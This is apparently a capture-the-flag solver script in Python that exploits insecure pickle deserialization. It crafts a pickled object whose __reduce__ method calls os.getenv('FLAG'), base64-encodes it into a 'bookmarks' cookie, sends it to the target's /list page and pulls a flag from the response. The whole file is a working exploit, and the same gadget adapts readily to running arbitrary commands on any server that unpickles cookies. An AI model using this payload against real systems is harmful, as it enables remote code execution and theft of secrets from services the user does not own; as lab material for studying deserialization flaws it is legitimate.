import base64, os, pickle, re, sys, urllib.request
base = sys.argv[1].rstrip('/')

class Env:
    # unpickles to os.getenv('FLAG') on the server
    def __reduce__(self):
        return (os.getenv, ("FLAG",))

# insecure pickle deserialization of the bookmarks cookie; Jinja reads item.name from a dict
payload = base64.b64encode(pickle.dumps([{"name": Env(), "url": "http://x"}], protocol=0)).decode()
req = urllib.request.Request(base + "/list", headers={"Cookie": f"bookmarks={payload}; user=a"})
txt = urllib.request.urlopen(req).read().decode()
m = re.search(r"FLAG\{[0-9a-f]+\}", txt)
print(m.group(0) if m else txt[-1500:])
sys.exit(0 if m else 1)
